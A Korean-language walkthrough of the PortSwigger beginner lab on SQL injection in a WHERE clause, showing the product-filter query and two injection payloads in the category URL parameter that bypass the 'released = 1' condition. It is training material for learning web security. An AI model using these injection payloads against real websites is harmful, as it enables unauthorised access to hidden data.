# WHERE 절의 SQL 인젝션으로 숨겨진 데이터 조회

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/lab-retrieve-hidden-data)
- 주제: SQL injection · 난이도: 초급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

카테고리 필터에 SQL 인젝션을 넣어, 아직 공개(released)되지 않은 상품까지 모두 보이게 한다.

## 정찰

상품 카테고리를 고르면 `GET /filter?category=Gifts` 요청이 나간다. 서버 쿼리는 대략 이렇다.

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

## 풀이

`category` 값에 주석이나 항상 참 조건을 넣어 `released = 1` 을 무력화한다.

```
GET /filter?category=Gifts'--
GET /filter?category=Gifts'+OR+1=1--
```

- `Gifts'--` : 뒤의 `AND released = 1` 을 통째로 주석 처리 → Gifts 카테고리의 미공개 상품까지 표시
- `'+OR+1=1--` : 조건을 항상 참으로 만들어 **모든** 카테고리의 상품 표시

## 포인트

- URL 파라미터이므로 `--` 뒤에 올 문자가 주석 처리되는지 확인. 공백 문제를 피하려면 `--` 대신 `-- -` 또는 `%20` 사용.
